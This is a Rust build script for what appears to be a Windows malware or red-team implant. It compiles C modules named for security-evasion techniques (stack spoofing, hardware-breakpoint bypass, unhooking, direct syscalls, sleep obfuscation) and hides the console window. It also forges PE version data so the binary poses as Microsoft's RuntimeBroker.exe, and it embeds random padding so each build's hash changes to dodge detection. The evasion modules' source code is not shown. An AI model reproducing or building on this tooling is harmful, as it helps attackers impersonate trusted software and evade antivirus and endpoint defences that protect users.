// build.rs - Compile native C stealth code, set Windows subsystem,
//            add PE resources (version info + icon), and generate random padding

fn main() {
    let target = std::env::var("TARGET").unwrap_or_default();
    
    if target.contains("windows") {
        // ═══════════════════════════════════════════════════════════════
        // 1. Compile all native C modules into a single static library
        //    Pure C — no g++ dependency required for cross-compilation.
        // ═══════════════════════════════════════════════════════════════
        cc::Build::new()
            .file("src/native/c/ghoststack.c")
            .file("src/native/c/hwbp_bypass.c")
            .file("src/native/c/unhook.c")
            .file("src/native/c/direct_syscalls.c")
            .file("src/native/c/peb_resolver.c")
            .file("src/native/c/foliage_sleep.c")
            .include("src/native/c")
            .flag_if_supported("-std=c11")
            .flag_if_supported("/std:c11")
            .warnings(false)
            .compile("ztl_native_v2");
        
        // For MinGW/GNU: compile the ASM stubs (GAS syntax)
        if target.contains("gnu") {
            cc::Build::new()
                .file("src/native/syscalls.S")
                .compile("ztl_syscalls");
            
            // GhostStack ASM stubs (GAS syntax)
            cc::Build::new()
                .file("src/native/asm/ghoststack.S")
                .compile("ztl_ghoststack");
            
            // MinGW linker flag for GUI subsystem
            println!("cargo:rustc-link-arg=-Wl,--subsystem,windows");
        } else {
            // MSVC: ASM stubs are inline in the C++ (shellcode approach)
            // GhostStack MASM stubs would need ml64.exe -- handled by C fallback
            println!("cargo:rustc-link-arg=/SUBSYSTEM:WINDOWS");
            println!("cargo:rustc-link-arg=/ENTRY:mainCRTStartup");
        }
        
        // ═══════════════════════════════════════════════════════════════
        // 2. PE Resource Spoofing (version info)
        // Makes binary look like legitimate Windows software
        // ═══════════════════════════════════════════════════════════════
        let mut res = winres::WindowsResource::new();
        res.set("OriginalFilename", "RuntimeBroker.exe");
        res.set("FileDescription", "Runtime Broker");
        res.set("ProductName", "Microsoft\u{00AE} Windows\u{00AE} Operating System");
        res.set("CompanyName", "Microsoft Corporation");
        res.set("LegalCopyright", "\u{00A9} Microsoft Corporation. All rights reserved.");
        res.set("FileVersion", "10.0.26100.1");
        res.set("ProductVersion", "10.0.26100.1");
        res.set("InternalName", "RuntimeBroker.exe");
        // Ignore errors on cross-compilation (windres may not be available)
        let _ = res.compile();
    }
    
    // ═══════════════════════════════════════════════════════════════
    // 3. Generate random padding (changes binary hash every build)
    // ═══════════════════════════════════════════════════════════════
    generate_padding();
    
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=src/native/c/ghoststack.c");
    println!("cargo:rerun-if-changed=src/native/c/ghoststack.h");
    println!("cargo:rerun-if-changed=src/native/asm/ghoststack.S");
    println!("cargo:rerun-if-changed=src/native/asm/ghoststack_masm.asm");
    println!("cargo:rerun-if-changed=src/native/c/hwbp_bypass.c");
    println!("cargo:rerun-if-changed=src/native/c/hwbp_bypass.h");
    println!("cargo:rerun-if-changed=src/native/c/unhook.c");
    println!("cargo:rerun-if-changed=src/native/c/direct_syscalls.c");
    println!("cargo:rerun-if-changed=src/native/c/peb_resolver.c");
    println!("cargo:rerun-if-changed=src/native/c/peb_resolver.h");
    println!("cargo:rerun-if-changed=src/native/c/foliage_sleep.c");
    println!("cargo:rerun-if-changed=src/native/c/foliage_sleep.h");
}

/// Generate random padding data that gets embedded in the binary.
/// Every build produces a different SHA-256 hash.
fn generate_padding() {
    use rand::Rng;
    use std::fs;
    
    let out_dir = std::env::var("OUT_DIR").unwrap();
    let mut rng = rand::thread_rng();
    
    // Generate 64KB-128KB of random padding
    let size = rng.gen_range(65536usize..131072);
    let padding: Vec<u8> = (0..size).map(|_| rng.gen()).collect();
    
    let path = format!("{}/build_padding.bin", out_dir);
    fs::write(&path, &padding).expect("Failed to write padding");
}
